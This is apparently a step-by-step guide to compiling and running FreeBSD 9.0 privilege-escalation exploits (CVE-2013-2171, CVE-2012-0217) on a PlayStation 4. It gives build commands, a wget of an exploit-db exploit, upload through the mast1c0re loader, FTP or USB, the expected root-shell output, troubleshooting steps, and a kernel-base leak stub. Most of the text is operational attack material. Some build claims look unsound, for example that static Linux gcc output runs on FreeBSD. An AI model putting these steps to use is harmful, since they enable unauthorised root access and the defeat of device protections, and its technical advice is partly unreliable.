# PS4 FREEBSD EXPLOIT COMPILATION GUIDE

## METHOD 1: PS4 SDK (If You Have It)

```bash
# If you have official PS4 SDK
clang -target x86_64-scei-ps4 -o cve-2013-2171 cve-2013-2171-ps4.c
clang -target x86_64-scei-ps4 -o cve-2012-0217 cve-2012-0217-ps4.c
clang -target x86_64-scei-ps4 -o vuln-check ps4-vuln-check.c
```

## METHOD 2: FreeBSD 9.0 Cross-Compiler (Most Compatible)

```bash
# Install FreeBSD 9.0 toolchain
# On Linux:
sudo apt-get install gcc-multilib

# Compile as static binaries for FreeBSD x86-64
gcc -static -m64 -o cve-2013-2171 cve-2013-2171-ps4.c
gcc -static -m64 -o cve-2012-0217 cve-2012-0217-ps4.c  
gcc -static -m64 -o vuln-check ps4-vuln-check.c

# Strip symbols (smaller binary)
strip cve-2013-2171
strip cve-2012-0217
strip vuln-check
```

## METHOD 3: Native FreeBSD 9.0 (Most Reliable)

```bash
# Install FreeBSD 9.0 in VM
# Then compile natively:
cc -o cve-2013-2171 cve-2013-2171-ps4.c
cc -o cve-2012-0217 cve-2012-0217-ps4.c
cc -o vuln-check ps4-vuln-check.c

# Test locally first
./vuln-check
```

## METHOD 4: Use Pre-Built FreeBSD Binary

```bash
# The original exploit from exploit-db works on FreeBSD 9.0
# Just download and compile:
wget https://www.exploit-db.com/download/26368
gcc 26368.c -o exploit
```

## DEPLOYMENT TO PS4

### Option A: Via Mast1c0re PS2 Sandbox

```bash
# 1. Compile exploit
gcc -static -o exploit cve-2013-2171-ps4.c

# 2. Upload to PS4 via mast1c0re network loader
python3 mast1c0re-send-file.py --ip YOUR_PS4_IP --file exploit

# 3. Execute from PS2 sandbox
# The PS2 emulator can execute x86-64 binaries on PS4
```

### Option B: Via USB

```bash
# 1. Copy to USB drive
cp exploit /media/usb/

# 2. On PS4, copy to accessible location
# (if you have any file access method)
```

### Option C: Via Network (If Accessible)

```bash
# If PS4 has FTP/HTTP server running:
curl -T exploit ftp://PS4_IP/
```

## TESTING WORKFLOW

```bash
# Step 1: Check if vulnerable
./vuln-check

# Expected output:
# [+] This is FreeBSD 9.0 - VULNERABLE!
# [+] Intel CPU detected - CVE-2012-0217 is EXPLOITABLE!
# [+] ptrace(PT_TRACE_ME) succeeded!
# [+] CVE-2013-2171 is EXPLOITABLE!

# Step 2: Run exploit
./cve-2013-2171

# Expected output:
# [+] mmap() successful
# [+] ptrace(PT_IO) successful!
# [+] SUCCESS!
# # (root shell)

# Step 3: Verify root access
id
# Expected: uid=0(root) gid=0(wheel)
```

## TROUBLESHOOTING

### If compilation fails:

**Error: "cannot find -lc"**
```bash
# Need static compilation
gcc -static -o exploit cve-2013-2171-ps4.c
```

**Error: "undefined reference to pthread_create"**
```bash
# Add pthread library
gcc -o exploit cve-2013-2171-ps4.c -lpthread
```

### If exploit fails on PS4:

**"ptrace: Operation not permitted"**
- ptrace is disabled (security.bsd.unprivileged_proc_debug=0)
- Run from different context (mast1c0re sandbox)

**"open target: No such file or directory"**
- Target binary path is wrong
- Edit TG1/TG2/TG3/TG4 defines in source code
- Find actual setuid binaries on PS4

**"Still uid=1001 (not root)"**
- Target binary is not setuid
- Try different target
- Kernel might be patched (unlikely)

## MINIMAL TEST

If nothing else works, test the ORIGINAL exploit first:

```bash
# Download original
wget https://www.exploit-db.com/download/26368 -O original.c

# Compile
gcc original.c -o original

# Test on FreeBSD 9.0 VM first
./original

# If it works on VM, try on PS4
```

## WHAT TO DO IF IT WORKS

```bash
# You're root! Now:

# 1. Disable sandbox
# 2. Mount filesystems read-write
# 3. Install homebrew enabler (HEN)
# 4. Dump kernel for analysis
# 5. Create persistent jailbreak

# But first, just verify:
id              # Should show uid=0
whoami          # Should show root
ls /system      # Should be accessible
```

## INTEGRATION WITH MAST1C0RE

```c
// In cve-2012-0217-ps4.c, replace leak_kernel_base_mast1c0re():

unsigned long leak_kernel_base_mast1c0re() {
    // Use actual mast1c0re function
    unsigned long kernel_ptr = PS_Breakout_readMemoryU64(KNOWN_KERNEL_POINTER);
    unsigned long kernel_base = kernel_ptr & 0xFFFFFFFF00000000UL;
    return kernel_base;
}

// Then compile with mast1c0re includes
```

## SUMMARY

**Easiest method:**
1. FreeBSD 9.0 VM
2. Compile with `cc -o exploit cve-2013-2171-ps4.c`
3. Test in VM first
4. Copy binary to PS4
5. Run via mast1c0re

**Expected result:**
- Binary is ~20-50KB
- Runs on any FreeBSD 9.0 system
- Should work on PS4 if kernel is unpatched
- Gets root shell if successful
